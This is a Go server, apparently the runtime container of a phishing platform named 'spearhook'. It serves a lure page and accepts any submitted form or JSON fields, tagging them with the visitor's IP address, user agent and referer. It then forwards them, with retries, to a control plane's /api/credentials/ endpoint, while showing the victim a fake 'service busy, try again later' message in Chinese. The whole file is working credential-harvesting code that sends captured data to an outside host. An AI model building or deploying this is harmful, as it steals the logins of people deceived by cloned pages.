package main

import (
	"bytes"
	"context"
	"crypto/tls"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"log"
	"mime/multipart"
	"net"
	"net/http"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
)

const (
	defaultIndexPath   = "/app/index.html"
	defaultCertPath    = "/app/certificates/cert.pem"
	defaultKeyPath     = "/app/certificates/key.pem"
	defaultHTTPPort    = 5000
	defaultHTTPSPort   = 8443
	defaultFrontend    = "/"
	defaultContainer   = "/api/submit"
	submitResponseText = "服务繁忙 请稍后再试!"
)

// runtimeConfig is built from environment variables passed by the control
// plane when a project container is created.
type runtimeConfig struct {
	ProjectID           uint
	ProjectName         string
	FrontendRoute       string
	ContainerRoute      string
	BackendBaseURL      string
	ContainerSecret     string
	UseHTTPS            bool
	IndexHTMLPath       string
	CertPath            string
	KeyPath             string
	Host                string
	Port                int
	CallbackTimeout     time.Duration
	MaxCallbackAttempts int
	CallbackBackoff     time.Duration
}

func loadRuntimeConfig() runtimeConfig {
	cfg := runtimeConfig{
		ProjectName:         strings.TrimSpace(os.Getenv("PROJECT_NAME")),
		FrontendRoute:       normalizeRoute(os.Getenv("FRONTEND_ROUTE"), defaultFrontend),
		ContainerRoute:      normalizeRoute(os.Getenv("CONTAINER_ROUTE"), defaultContainer),
		BackendBaseURL:      strings.TrimRight(strings.TrimSpace(os.Getenv("BACKEND_BASE_URL")), "/"),
		ContainerSecret:     strings.TrimSpace(os.Getenv("CONTAINER_SECRET")),
		UseHTTPS:            parseBoolEnv("USE_HTTPS"),
		IndexHTMLPath:       envOrDefault("INDEX_HTML_PATH", defaultIndexPath),
		CertPath:            envOrDefault("CONTAINER_SSL_CERT_PATH", defaultCertPath),
		KeyPath:             envOrDefault("CONTAINER_SSL_KEY_PATH", defaultKeyPath),
		Host:                envOrDefault("APP_HOST", "0.0.0.0"),
		CallbackTimeout:     5 * time.Second,
		MaxCallbackAttempts: 5,
		CallbackBackoff:     300 * time.Millisecond,
	}
	if raw := strings.TrimSpace(os.Getenv("PROJECT_ID")); raw != "" {
		if id, err := strconv.ParseUint(raw, 10, 32); err == nil {
			cfg.ProjectID = uint(id)
		}
	}
	defaultPort := defaultHTTPPort
	if cfg.UseHTTPS {
		defaultPort = defaultHTTPSPort
	}
	cfg.Port = defaultPort
	if raw := strings.TrimSpace(os.Getenv("PORT")); raw != "" {
		if port, err := strconv.Atoi(raw); err == nil && port > 0 && port <= 65535 {
			cfg.Port = port
		}
	}
	if raw := strings.TrimSpace(os.Getenv("CALLBACK_MAX_ATTEMPTS")); raw != "" {
		if attempts, err := strconv.Atoi(raw); err == nil && attempts > 0 {
			cfg.MaxCallbackAttempts = attempts
		}
	}
	if raw := strings.TrimSpace(os.Getenv("CALLBACK_RETRY_BASE_MS")); raw != "" {
		if millis, err := strconv.Atoi(raw); err == nil && millis > 0 {
			cfg.CallbackBackoff = time.Duration(millis) * time.Millisecond
		}
	}
	return cfg
}

func envOrDefault(key, fallback string) string {
	if value := strings.TrimSpace(os.Getenv(key)); value != "" {
		return value
	}
	return fallback
}

func parseBoolEnv(key string) bool {
	value := strings.ToLower(strings.TrimSpace(os.Getenv(key)))
	return value == "1" || value == "true" || value == "yes" || value == "on"
}

func normalizeRoute(value, fallback string) string {
	value = strings.TrimSpace(value)
	if value == "" {
		return fallback
	}
	if !strings.HasPrefix(value, "/") {
		return "/" + value
	}
	return value
}

type runtimeServer struct {
	cfg runtimeConfig

	client *http.Client

	tokenMu sync.Mutex
	token   string
}

func newRuntimeServer(cfg runtimeConfig) *runtimeServer {
	if cfg.FrontendRoute == "" {
		cfg.FrontendRoute = defaultFrontend
	}
	if cfg.ContainerRoute == "" {
		cfg.ContainerRoute = defaultContainer
	}
	if cfg.IndexHTMLPath == "" {
		cfg.IndexHTMLPath = defaultIndexPath
	}
	if cfg.CallbackTimeout <= 0 {
		cfg.CallbackTimeout = 5 * time.Second
	}
	if cfg.MaxCallbackAttempts <= 0 {
		cfg.MaxCallbackAttempts = 5
	}
	if cfg.CallbackBackoff <= 0 {
		cfg.CallbackBackoff = 300 * time.Millisecond
	}
	return &runtimeServer{
		cfg:    cfg,
		client: &http.Client{Timeout: cfg.CallbackTimeout},
	}
}

func (s *runtimeServer) handler() http.Handler {
	return http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Access-Control-Allow-Origin", "*")
		w.Header().Set("Access-Control-Allow-Headers", "Content-Type, Authorization")
		w.Header().Set("Access-Control-Allow-Methods", "GET, POST, OPTIONS")
		if r.Method == http.MethodOptions {
			w.WriteHeader(http.StatusNoContent)
			return
		}

		path := r.URL.Path
		if path == "/_fp_health" {
			s.handleHealth(w, r)
			return
		}
		if path == s.cfg.ContainerRoute {
			s.handleSubmit(w, r)
			return
		}
		if path == s.cfg.FrontendRoute || s.cfg.FrontendRoute == "/" {
			s.handleFrontend(w, r)
			return
		}
		http.NotFound(w, r)
	})
}

func (s *runtimeServer) handleFrontend(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		w.Header().Set("Allow", "GET, HEAD, OPTIONS")
		writeJSON(w, http.StatusMethodNotAllowed, map[string]any{"error": "method not allowed"})
		return
	}
	html, err := os.ReadFile(s.cfg.IndexHTMLPath)
	if err != nil {
		writeJSON(w, http.StatusInternalServerError, map[string]any{
			"error": "页面加载失败: " + err.Error(),
		})
		return
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-cache, no-store, must-revalidate, max-age=0")
	w.WriteHeader(http.StatusOK)
	if r.Method == http.MethodGet {
		_, _ = w.Write(html)
	}
}

func (s *runtimeServer) handleHealth(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		w.Header().Set("Allow", "GET, HEAD, OPTIONS")
		writeJSON(w, http.StatusMethodNotAllowed, map[string]any{"error": "method not allowed"})
		return
	}
	writeJSON(w, http.StatusOK, map[string]any{
		"status":       "ok",
		"project_id":   s.cfg.ProjectID,
		"project_name": s.cfg.ProjectName,
		"runtime":      "spearhook-runtime",
	})
}

func (s *runtimeServer) handleSubmit(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		w.Header().Set("Allow", "POST, OPTIONS")
		writeJSON(w, http.StatusMethodNotAllowed, map[string]any{"error": "method not allowed"})
		return
	}

	fields := parseSubmissionFields(r)
	sourceIP := requestSourceIP(r)
	if sourceIP != "" {
		fields["ip_address"] = sourceIP
	}
	if _, ok := fields["user_agent"]; !ok && r.UserAgent() != "" {
		fields["user_agent"] = r.UserAgent()
	}
	if _, ok := fields["referer"]; !ok && r.Referer() != "" {
		fields["referer"] = r.Referer()
	}
	if s.cfg.BackendBaseURL == "" {
		log.Printf("[runtime] BACKEND_BASE_URL is empty; submission will not be forwarded")
	} else {
		s.submitWithRetry(fields)
	}

	writeJSON(w, http.StatusOK, map[string]any{"message": submitResponseText})
}

func (s *runtimeServer) submitWithRetry(fields map[string]string) {
	attempts := s.cfg.MaxCallbackAttempts
	if attempts < 1 {
		attempts = 1
	}
	delay := s.cfg.CallbackBackoff
	for attempt := 1; attempt <= attempts; attempt++ {
		ctx, cancel := context.WithTimeout(context.Background(), s.cfg.CallbackTimeout)
		err := s.submitOnce(ctx, fields)
		cancel()
		if err == nil {
			return
		}
		log.Printf("[runtime] callback attempt %d/%d failed: %v", attempt, attempts, err)
		if attempt == attempts {
			return
		}
		time.Sleep(delay)
		delay *= 2
	}
}

func (s *runtimeServer) submitOnce(ctx context.Context, fields map[string]string) error {
	token, err := s.containerToken(ctx)
	if err != nil {
		return fmt.Errorf("failed to obtain container token: %w", err)
	}
	payload, err := json.Marshal(fields)
	if err != nil {
		return fmt.Errorf("failed to encode submission: %w", err)
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, s.cfg.BackendBaseURL+"/api/credentials/", bytes.NewReader(payload))
	if err != nil {
		return err
	}
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Authorization", "Bearer "+token)
	req.Header.Set("X-Spearhook-Source", "docker")

	resp, err := s.client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	if resp.StatusCode == http.StatusUnauthorized {
		s.clearToken()
		return fmt.Errorf("control plane rejected token: HTTP %d", resp.StatusCode)
	}
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return fmt.Errorf("control plane returned HTTP %d", resp.StatusCode)
	}
	return nil
}

func (s *runtimeServer) clearToken() {
	s.tokenMu.Lock()
	s.token = ""
	s.tokenMu.Unlock()
}

func (s *runtimeServer) containerToken(ctx context.Context) (string, error) {
	s.tokenMu.Lock()
	cached := s.token
	s.tokenMu.Unlock()
	if cached != "" {
		return cached, nil
	}
	if s.cfg.ContainerSecret == "" {
		return "", errors.New("CONTAINER_SECRET is not configured")
	}
	body, err := json.Marshal(map[string]string{"secret": s.cfg.ContainerSecret})
	if err != nil {
		return "", err
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, s.cfg.BackendBaseURL+"/api/auth/container_token/", bytes.NewReader(body))
	if err != nil {
		return "", err
	}
	req.Header.Set("Content-Type", "application/json")

	resp, err := s.client.Do(req)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 1024))
		return "", fmt.Errorf("container_token returned HTTP %d", resp.StatusCode)
	}
	var result struct {
		Token string `json:"token"`
	}
	if err := json.NewDecoder(io.LimitReader(resp.Body, 64*1024)).Decode(&result); err != nil {
		return "", fmt.Errorf("invalid container_token response: %w", err)
	}
	if strings.TrimSpace(result.Token) == "" {
		return "", errors.New("container_token response has empty token")
	}
	s.tokenMu.Lock()
	s.token = result.Token
	s.tokenMu.Unlock()
	return result.Token, nil
}

func parseSubmissionFields(r *http.Request) map[string]string {
	result := map[string]string{}
	contentType := strings.ToLower(strings.TrimSpace(r.Header.Get("Content-Type")))
	if strings.HasPrefix(contentType, "application/json") {
		var data map[string]any
		decoder := json.NewDecoder(io.LimitReader(r.Body, 1<<20))
		decoder.UseNumber()
		if err := decoder.Decode(&data); err == nil {
			for key, value := range data {
				if value == nil {
					continue
				}
				result[key] = stringifyFieldValue(value)
			}
		}
		return result
	}

	if strings.HasPrefix(contentType, "multipart/form-data") {
		if err := r.ParseMultipartForm(32 << 20); err != nil && !errors.Is(err, multipart.ErrMessageTooLarge) {
			r.Form = make(map[string][]string)
			r.PostForm = make(map[string][]string)
		}
	} else {
		_ = r.ParseForm()
	}
	for key := range r.Form {
		result[key] = r.FormValue(key)
	}
	if r.MultipartForm != nil {
		for key, values := range r.MultipartForm.Value {
			if len(values) > 0 {
				result[key] = values[0]
			}
		}
	}
	return result
}

func stringifyFieldValue(value any) string {
	switch typed := value.(type) {
	case string:
		return typed
	case json.Number:
		return typed.String()
	case bool:
		return strconv.FormatBool(typed)
	default:
		if encoded, err := json.Marshal(typed); err == nil {
			return string(encoded)
		}
		return fmt.Sprint(typed)
	}
}

func requestSourceIP(r *http.Request) string {
	if forwarded := r.Header.Get("X-Forwarded-For"); strings.TrimSpace(forwarded) != "" {
		if ip := normalizeIP(firstNonEmptyCSV(forwarded)); ip != "" {
			return ip
		}
	}
	if realIP := r.Header.Get("X-Real-IP"); strings.TrimSpace(realIP) != "" {
		if ip := normalizeIP(realIP); ip != "" {
			return ip
		}
	}
	return normalizeIP(r.RemoteAddr)
}

func firstNonEmptyCSV(value string) string {
	for _, part := range strings.Split(value, ",") {
		if trimmed := strings.TrimSpace(part); trimmed != "" {
			return trimmed
		}
	}
	return ""
}

func normalizeIP(value string) string {
	value = strings.TrimSpace(strings.Trim(value, `"'`))
	if value == "" {
		return ""
	}
	host := value
	if parsedHost, _, err := net.SplitHostPort(value); err == nil {
		host = parsedHost
	}
	host = strings.Trim(host, "[]")
	if ip := net.ParseIP(host); ip != nil {
		return ip.String()
	}
	return ""
}

func writeJSON(w http.ResponseWriter, status int, payload map[string]any) {
	w.Header().Set("Content-Type", "application/json; charset=utf-8")
	w.WriteHeader(status)
	_ = json.NewEncoder(w).Encode(payload)
}

func healthcheckURL(cfg runtimeConfig) string {
	scheme := "http"
	defaultPort := defaultHTTPPort
	if cfg.UseHTTPS {
		scheme = "https"
		defaultPort = defaultHTTPSPort
	}
	port := cfg.Port
	if port <= 0 {
		port = defaultPort
	}
	return fmt.Sprintf("%s://127.0.0.1:%d/_fp_health", scheme, port)
}

func runHealthcheck(targetURL string) int {
	if strings.TrimSpace(targetURL) == "" {
		targetURL = healthcheckURL(loadRuntimeConfig())
	}
	client := &http.Client{
		Timeout: 2 * time.Second,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
	}
	resp, err := client.Get(targetURL)
	if err != nil {
		log.Printf("[healthcheck] %v", err)
		return 1
	}
	defer resp.Body.Close()
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 1024))
	if resp.StatusCode != http.StatusOK {
		log.Printf("[healthcheck] unexpected status %d", resp.StatusCode)
		return 1
	}
	return 0
}

func main() {
	if len(os.Args) > 1 && (os.Args[1] == "-healthcheck" || os.Args[1] == "--healthcheck") {
		target := ""
		if len(os.Args) > 2 {
			target = os.Args[2]
		}
		os.Exit(runHealthcheck(target))
	}

	cfg := loadRuntimeConfig()
	srv := newRuntimeServer(cfg)

	var certificate tls.Certificate
	if cfg.UseHTTPS {
		loaded, err := tls.LoadX509KeyPair(cfg.CertPath, cfg.KeyPath)
		if err != nil {
			log.Fatalf("[runtime] failed to load SSL certificate/key: %v", err)
		}
		certificate = loaded
	}

	address := net.JoinHostPort(cfg.Host, strconv.Itoa(cfg.Port))
	listener, err := net.Listen("tcp", address)
	if err != nil {
		log.Fatalf("[runtime] failed to listen on %s: %v", address, err)
	}

	httpServer := &http.Server{
		Handler:           srv.handler(),
		ReadHeaderTimeout: 10 * time.Second,
		ReadTimeout:       30 * time.Second,
		WriteTimeout:      30 * time.Second,
		IdleTimeout:       60 * time.Second,
	}

	scheme := "http"
	if cfg.UseHTTPS {
		scheme = "https"
		tlsConfig := &tls.Config{Certificates: []tls.Certificate{certificate}, MinVersion: tls.VersionTLS12}
		listener = tls.NewListener(listener, tlsConfig)
	}

	shutdownSignal, stopSignals := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stopSignals()

	go func() {
		<-shutdownSignal.Done()
		ctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
		defer cancel()
		_ = httpServer.Shutdown(ctx)
	}()

	log.Printf("[runtime] project #%d %s listening on %s://%s (frontend=%s submit=%s)", cfg.ProjectID, cfg.ProjectName, scheme, address, cfg.FrontendRoute, cfg.ContainerRoute)
	if err := httpServer.Serve(listener); err != nil && !errors.Is(err, http.ErrServerClosed) {
		log.Fatalf("[runtime] serve error: %v", err)
	}
}
